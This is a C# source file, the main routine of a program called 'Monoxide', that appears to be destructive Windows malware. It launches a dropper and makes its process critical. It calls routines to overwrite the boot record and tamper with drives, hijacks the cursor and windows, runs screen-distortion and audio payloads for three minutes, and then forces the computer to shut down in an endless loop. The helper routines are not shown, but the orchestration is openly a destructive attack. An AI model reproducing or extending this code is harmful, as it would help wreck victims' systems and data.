using System;
using System.Diagnostics;
using System.Drawing;
using System.Threading;
using System.Windows.Forms;

using static Monoxide.API;
using static Monoxide.destruction;
using static Monoxide.extra_payloads;
using static Monoxide.math;
using static Monoxide.payloads;
using static Monoxide.rdtsc;

namespace Monoxide
{
    class main
    {
        public static IntPtr hwndDesktop, hdcDesktop, hMsgHook;
        public static Rectangle rcScrBounds;
        private static readonly Stopwatch sw = new Stopwatch();
        public static int nCounter => (int)(sw.ElapsedMilliseconds / TIMER_DELAY);

        private static void Initialize()
        {
            try
            {
                SetProcessDPIAware();
            }
            catch (EntryPointNotFoundException) { }

            hwndDesktop = IntPtr.Zero;
            hdcDesktop = GetDC(hwndDesktop);

            SeedXorshift32((UInt32)Timestamp());
            InitializeSine();
            rcScrBounds = SystemInformation.VirtualScreen;

            sw.Restart();
        }

        private static int Main(string[] args)
        {
            Initialize();

            if (!ExecuteDropper())
                return 0;

            if (!SetProcessCritical())
            {
                new Thread(OverwriteBoot).Start();
                Thread.Sleep(1000);
                ForceShutdownComputer();

                return 0;
            }

            Thread.Sleep(5000);
            new Thread(MessageBoxThread).Start();
            Thread.Sleep(1000);

            DriveMess();

            new Thread(OverwriteBoot).Start();
            new Thread(EnumGlobalWnd).Start();
            new Thread(CursorClicker).Start();
            new Thread(CursorMess).Start();

            Thread hCursorDraw = new Thread(CursorDraw);
            hCursorDraw.Start();

            bool createdNew;
            new Mutex(true, "Monoxide.exe", out createdNew);

            if (!createdNew)
            {
                ForceShutdownComputer();
                return 0;
            }

            unsafe
            {
                pGdiShaders[0] = new GDI_SHADER_PARAMS(GdiShader1, null, PostGdiShader1);
                pGdiShaders[1] = new GDI_SHADER_PARAMS(GdiShader2, null, PostGdiShader2);
                pGdiShaders[2] = new GDI_SHADER_PARAMS(GdiShader3, null, PostGdiShader3);
                pGdiShaders[3] = new GDI_SHADER_PARAMS(GdiShader4, null, PostGdiShader2);
                pGdiShaders[4] = new GDI_SHADER_PARAMS(GdiShader5, null, PostGdiShader4);
                pGdiShaders[5] = new GDI_SHADER_PARAMS(GdiShader6, null, PostGdiShader2);
                pGdiShaders[6] = new GDI_SHADER_PARAMS(GdiShader7, null, PostGdiShader5);
                pGdiShaders[7] = new GDI_SHADER_PARAMS(GdiShader8, PreGdiShader1, PostGdiShader6);
                pGdiShaders[8] = new GDI_SHADER_PARAMS(GdiShader9, null, null);
                pGdiShaders[9] = new GDI_SHADER_PARAMS(GdiShader10, null, null);
                pGdiShaders[10] = new GDI_SHADER_PARAMS(GdiShader11, null, null);
                pGdiShaders[11] = new GDI_SHADER_PARAMS(GdiShader12, null, null);
                pGdiShaders[12] = new GDI_SHADER_PARAMS(GdiShader13, null, null);
                pGdiShaders[13] = new GDI_SHADER_PARAMS(GdiShader14, null, PostGdiShader2);
                pGdiShaders[14] = new GDI_SHADER_PARAMS(GdiShader15, null, null);
                pGdiShaders[15] = new GDI_SHADER_PARAMS(GdiShader16, null, null);
                pGdiShaders[16] = new GDI_SHADER_PARAMS(GdiShader17, null, null);
                pGdiShaders[17] = new GDI_SHADER_PARAMS(GdiShader18, null, null);
                pGdiShaders[18] = new GDI_SHADER_PARAMS(GdiShader19, null, null);
                pGdiShaders[19] = new GDI_SHADER_PARAMS(GdiShader20, null, PostGdiShader2);
                pGdiShaders[20] = new GDI_SHADER_PARAMS(GdiShader21, null, PostGdiShader2);
                pGdiShaders[24] = new GDI_SHADER_PARAMS(FinalGdiShader, null, null);
            }

            pAudioSequences[0] = new AUDIO_SEQUENCE_PARAMS(48000, 48000 * 30, AudioSequence1, null, null);
            pAudioSequences[1] = new AUDIO_SEQUENCE_PARAMS(8000, 8000 * 30, AudioSequence2, null, null);
            pAudioSequences[2] = new AUDIO_SEQUENCE_PARAMS(8000, 8000 * 30, AudioSequence3, null, null);
            pAudioSequences[3] = new AUDIO_SEQUENCE_PARAMS(16000, 16000 * 30, AudioSequence4, null, null);
            pAudioSequences[4] = new AUDIO_SEQUENCE_PARAMS(8000, 8000 * 30, AudioSequence5, null, null);
            pAudioSequences[5] = new AUDIO_SEQUENCE_PARAMS(8000, 8000 * 30, AudioSequence6, null, null);
            pAudioSequences[6] = new AUDIO_SEQUENCE_PARAMS(12000, 12000 * 30, AudioSequence7, null, null);
            pAudioSequences[7] = new AUDIO_SEQUENCE_PARAMS(48000, 48000 * 30, AudioSequence8, null, null);
            pAudioSequences[8] = new AUDIO_SEQUENCE_PARAMS(48000, 48000 * 30, AudioSequence9, null, null);
            pAudioSequences[9] = new AUDIO_SEQUENCE_PARAMS(8000, 8000 * 30, AudioSequence10, null, null);
            pAudioSequences[10] = new AUDIO_SEQUENCE_PARAMS(8000, 8000 * 30, AudioSequence11, null, null);
            pAudioSequences[11] = new AUDIO_SEQUENCE_PARAMS(8000, 8000 * 30, AudioSequence12, null, null);
            pAudioSequences[12] = new AUDIO_SEQUENCE_PARAMS(16000, 16000 * 30, AudioSequence13, null, null);
            pAudioSequences[13] = new AUDIO_SEQUENCE_PARAMS(48000, 48000 * 30, AudioSequence14, null, null);
            pAudioSequences[14] = new AUDIO_SEQUENCE_PARAMS(48000, 48000 * 30, AudioSequence15, null, null);
            pAudioSequences[15] = new AUDIO_SEQUENCE_PARAMS(48000, 48000 * 30, AudioSequence16, null, null);
            pAudioSequences[24] = new AUDIO_SEQUENCE_PARAMS(48000, 48000 * 30, FinalAudioSequence, null, null);

            Thread hAudioThread = new Thread(AudioPayloadThread);
            hAudioThread.Start();

            while (true)
            {
                Thread hGdiThread = new Thread(GdiShaderThread);
                hGdiThread.Start(pGdiShaders[Xorshift32() % 21]);
                hGdiThread.Join((Xorshift32() % 3 != 0) ? PAYLOAD_MS : (int)((Xorshift32() % 5) * (PAYLOAD_MS / 4)));

                if (sw.ElapsedMilliseconds >= 180 * 1000)
                    break;
            }

            hAudioThread.Abort();
            hCursorDraw.Abort();

            new Thread(AudioSequenceThread).Start(pAudioSequences[24]);
            new Thread(GdiShaderThread).Start(pGdiShaders[24]);

            Thread.Sleep(100);

            while (true)
            {
                ForceShutdownComputer();
            }
        }
    }
}